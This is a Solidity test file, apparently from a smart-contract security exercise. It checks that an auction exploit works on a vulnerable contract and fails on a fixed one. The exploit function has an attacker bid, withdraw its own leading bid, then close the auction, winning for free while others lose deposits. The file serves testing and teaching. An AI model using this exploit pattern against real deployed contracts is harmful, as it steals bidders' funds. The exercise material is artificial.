// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Auction} from "../src/Auction.sol";
import {AuctionFixed} from "../src/AuctionFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IA { function bid() external payable; function withdraw() external; function close() external; function leader() external view returns (address); }
contract Level_T3_01_Test {
    address a = address(0xA11CE); address b = address(0xB0B); address thief = address(0xBAD);
    receive() external payable {}
    function _deploy(bool f) internal returns (IA x) { x = f ? IA(address(new AuctionFixed())) : IA(address(new Auction())); vm.deal(a, 4 ether); vm.prank(a); x.bid{value: 4 ether}(); vm.deal(b, 6 ether); vm.prank(b); x.bid{value: 6 ether}(); }
    function exploitExt(IA x) external { vm.deal(thief, 7 ether); vm.prank(thief); x.bid{value: 7 ether}(); vm.prank(thief); x.withdraw(); x.close(); }
    function test_exploitWorksOnVulnerable() public { IA x = _deploy(false); uint256 s = address(this).balance; this.exploitExt(x); require(x.leader() == thief && thief.balance == 7 ether && address(this).balance == s + 7 ether, "won for free; others paid"); vm.prank(b); (bool ok, ) = address(x).call(abi.encodeCall(IA.withdraw, ())); require(!ok, "b can't get the deposit back"); }
    function test_exploitFailsOnFixed() public { IA x = _deploy(true); bool ok; try this.exploitExt(x) { ok = true; } catch {} require(!ok && address(x).balance == 10 ether, "leader can't pull the bid"); }
    function _normal(IA x) internal { vm.prank(a); x.withdraw(); require(a.balance == 4 ether, "outbid refund"); uint256 s = address(this).balance; x.close(); require(address(this).balance == s + 6 ether && x.leader() == b, "seller paid"); vm.prank(b); x.withdraw(); require(b.balance == 0, "winner's deposit spent"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
